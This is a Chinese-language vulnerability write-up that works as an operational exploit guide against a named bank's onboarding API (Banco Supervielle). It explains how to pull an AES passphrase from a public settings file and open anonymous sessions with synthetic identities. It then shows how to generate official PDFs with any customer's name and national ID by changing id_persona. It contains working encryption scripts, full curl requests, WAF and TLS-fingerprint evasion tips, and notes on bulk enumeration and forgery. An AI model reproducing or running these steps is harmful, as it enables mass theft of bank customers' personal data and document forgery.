# hacetecliente 数字开户 `POST /onboarding/api/v1.0/pdf` 未授权生成任意客户的银行官方 PDF

实测目标：`https://<TARGET_HOST>/onboarding/api/v1.0/pdf`
（数字开户 onboarding SPA 后端，Spring Boot BFF + 下游 ms-onboarding，前置 F5 BIG-IP ASM）

相关但不同的条目（同一产品、同一根因，入口/影响不同，不要混为一条）：
- `hacetecliente-onboarding-personas-idor-session-mint-pii-enum` —— GET `/personas/{id_persona}` 越权读资料；
- `hacetecliente-onboarding-session-persona-binding-hijack-sufa` —— 409 的 consulta-oferta 把 session 绑到受害人 id。

## 0. 漏洞本质

- `/pdf` 只校验 `session-id` 是后端**真实存在**的会话，**不校验该会话与 body 里 `id_persona` 的归属**。
- 这个真实会话可以被任意匿名者免费创建：`POST /consulta-oferta` 用 AES 信封提交一条合成
  DNI / 邮箱 / 手机号即可换到 `id_session`，无需账号、Cookie、短信验证。
  **即使 `consulta-oferta` 返回 409（该 DNI 无可用套餐），会话此时也已在后端注册，继续打 `/pdf` 照样 200** ——
  这是本链最容易误判「不可用」的地方。
- `/pdf` 的响应**不经业务 AES 信封**：直接返回 `{"contenido":"<base64 PDF>"}`，取到即得成品文档。
- 文档主体（姓名、DNI、时间戳）完全由 body 的 `id_persona` 决定，与 session 绑定的人无关。

一句话：访问门槛 = 「一个可匿名免费领取的会话」+「body 里自己填的客户号」，两者之间没有绑定。

## 1. 前置条件

- 目标公网可达；无需任何账号 / Cookie / Authorization / token。
- 匿名可读 `/onboarding/assets/environment-specific-settings/settings.json`，内含口令 `leds`。
- 信封格式 = `IV 的 32 位 hex` + `base64(AES-256-CBC-PKCS7(key, 明文))`，`key = SHA-256(leds)`。
- 需要**一个存在**的 8 位数字 `id_persona`（内部客户号，低值且连续稠密；可先用
  `GET /onboarding/api/v1.0/personas/{id}` 或 `/personas/filtro?numero_documento=<DNI>` 确认存在性）。
- `curl`（走 OpenSSL）：F5 会按 TLS 指纹重置 python/urllib 客户端，**发请求只用 curl**；
  `python3 + cryptography/pypdf` 只做本地加解密与解析。
- 全程 `--noproxy '*'`；间隔 ≥2s/请求。

## 2. 取口令 `leds`

```bash
curl -sS --noproxy '*' \
  "https://<TARGET_HOST>/onboarding/assets/environment-specific-settings/settings.json" \
  -o settings.json
# 判据：200 / application/json / 约 1.2KB，键含 leds / backendUrl / apiKey ...
LEDS=$(python3 -c "import json;print(json.load(open('settings.json'))['leds'])")
```

```python
# enc.py —— 生成信封字段：python3 enc.py "<leds>" "<明文>"
import hashlib, base64, os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

PASS = sys.argv[1]
def enc(v):
    key = hashlib.sha256(PASS.encode()).digest()   # 32B → AES-256-CBC
    iv = os.urandom(16)
    p = padding.PKCS7(128).padder()
    d = p.update(v.encode()) + p.finalize()
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    return iv.hex() + base64.b64encode(e.update(d) + e.finalize()).decode()

print(enc(sys.argv[2]))
```

```python
# dec.py —— 解密 consulta-oferta 响应里的信封字段：python3 dec.py "<leds>" co.json
import hashlib, base64, json, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

KEY = hashlib.sha256(sys.argv[1].encode()).digest()
def dec(v):
    iv = bytes.fromhex(v[:32]); ct = base64.b64decode(v[32:])
    d = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
    out = d.update(ct) + d.finalize()
    u = padding.PKCS7(128).unpadder()
    return (u.update(out) + u.finalize()).decode()

def walk(o, pre=""):
    if isinstance(o, dict):
        for k, v in o.items(): walk(v, pre + "." + k)
    elif isinstance(o, list):
        for i, v in enumerate(o): walk(v, pre + f"[{i}]")
    else:
        s = str(o)
        try:
            if len(s) > 32 and all(c in "0123456789abcdef" for c in s[:32].lower()):
                print(pre, "=", dec(s))
        except Exception:
            pass

walk(json.load(open(sys.argv[2])))
```

## 3. 匿名建会话（合成身份，不要求真实客户）

```bash
SID=$(python3 -c 'import uuid;print(uuid.uuid4())')
DNI_ENC=$(python3 enc.py "$LEDS" "31555001")            # 任意 8 位合成 DNI
MAIL_ENC=$(python3 enc.py "$LEDS" "zz.syn31555@example.com")
TEL_ENC=$(python3 enc.py "$LEDS" "1100000000")

curl -sS --noproxy '*' -i -X POST \
  "https://<TARGET_HOST>/onboarding/api/v1.0/consulta-oferta?canal=autogestion&deal=9999" \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data-binary "{\"numero_documento\":\"$DNI_ENC\",\"email\":\"$MAIL_ENC\",\"telefono\":{\"numero\":\"$TEL_ENC\"}}" \
  -o co.out
```

判据：
- **200** → 业务体含 `id_session`（真实服务端会话），解密 `id_persona` 得到本次合成 lead 自己的 id；
- **409**（「No tiene cuentas con paquetes plan sueldo o plan social bloqueadas」）→ **不算失败**，
  会话已注册，直接进第 4 步（实测 409 后 `/pdf` 仍 200）。

## 4. 核心请求：用自控会话为任意客户生成 PDF

```bash
curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H "session-id: $SID" \
  --data '{"id_persona":<OTHER_ID_PERSONA>,"tipo_formulario":"anexo","nombre_provincia":"Buenos Aires"}' \
  "https://<TARGET_HOST>/onboarding/api/v1.0/pdf" \
  -o pdf.json -w '%{http_code} %{size_download}\n'
```

实测回显：`200` / 约 **518KB** / `application/json`：

```json
{"contenido":"JVBERi0xLjcKJeLjz9MKMzg3NyAwIG9iago..."}
```

## 5. 真判据（必须落到 PDF 正文，别只看 200）

```bash
python3 -c "import base64,json;d=json.load(open('pdf.json'));open('out.pdf','wb').write(base64.b64decode(d['contenido']))"
python3 - <<'PY'
from pypdf import PdfReader
r = PdfReader("out.pdf")
print(len(r.pages), r.metadata)
print(r.pages[-1].extract_text()[-400:])
PY
```

成立判据（全中才算命中）：
- 魔数 `%PDF-1.7`，3 页，元数据 `Author=Banco Supervielle`；
- 正文尾部依次为「**该客户的真实姓名 / DNI / 时间戳 / id_session**」；
- **归属无关对照**：同一 `session-id` 先生成自身 `id_persona` 的文档，再改投他人
  `id_persona`，尾部姓名随之改变 → 文档主体只由 body 决定；
- **换人复现**：再取一个互不相关的真实客户 id 重放，尾部变成另一个姓名+DNI（实测 2/2）。

## 6. 阴性对照（排除「泛化 200」误判）

| 请求 | 回显 | 结论 |
|---|---|---|
| 未注册的 UUID 直投 `/pdf` | `500`，`NullPointerException: Cannot invoke ...SessionEntity.getOrigenId() because "session" is null` | session-id 必须真实存在 |
| 有效会话 + `id_persona` 不存在（如 `990000123`） | `500`，`ExternalApiException`（下游无此人） | 目标客户必须有记录 |
| 有效会话 + 存在的他人 `id_persona` | `200` + 可解出 PDF，尾部为该客户姓名+DNI | 未授权成立 |

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| `500` NPE「...because "session" is null」 | `session-id` 没在服务端注册 / 已过期；先走第 3 步 |
| `500` `ExternalApiException` | 该 `id_persona` 不存在；先用已知存在的 id 做阳性对照 |
| `9819B text/html「Solicitud Rechazada」` | F5 ASM 按 URL×方法拦截，不是 404；换时段/UA，或参考 ASM 方法绕过条目 |
| 连接重置 / 拿到 HTML 代理页 | 缺 `--noproxy '*'`，或客户端 TLS 指纹被 F5 拦（改用 curl） |
| `409` on consulta-oferta | 不代表失败：会话已注册，继续打 `/pdf` |
| PDF 打不开 / 不是 PDF | base64 解错对象：必须取 JSON 的 `contenido` 字段 |
| 解密 BadPadding | 没用 `SHA-256(leds)` 当 key / IV 非 32 位 hex / 非 PKCS7 |

## 8. 影响

- 匿名者可把**数值型 `id_persona` 批量兑成「银行署名 + 时间戳 + 姓名 + DNI」的成文 PDF**
  （Anexo Comisiones 类表单），既是批量 PII 外带，也是文档伪造/冒充面（可作为资信证明、开户或
  社工材料使用）。
- 与 `GET /personas/{id_persona}` 越权读串联：先用 filtro（DNI→id）或连号枚举拿到 id，再出成品文档。
- 会话归属不校验是本产品 onboarding API 的系统性问题（见同产品另两条 kb），修单点不解决问题。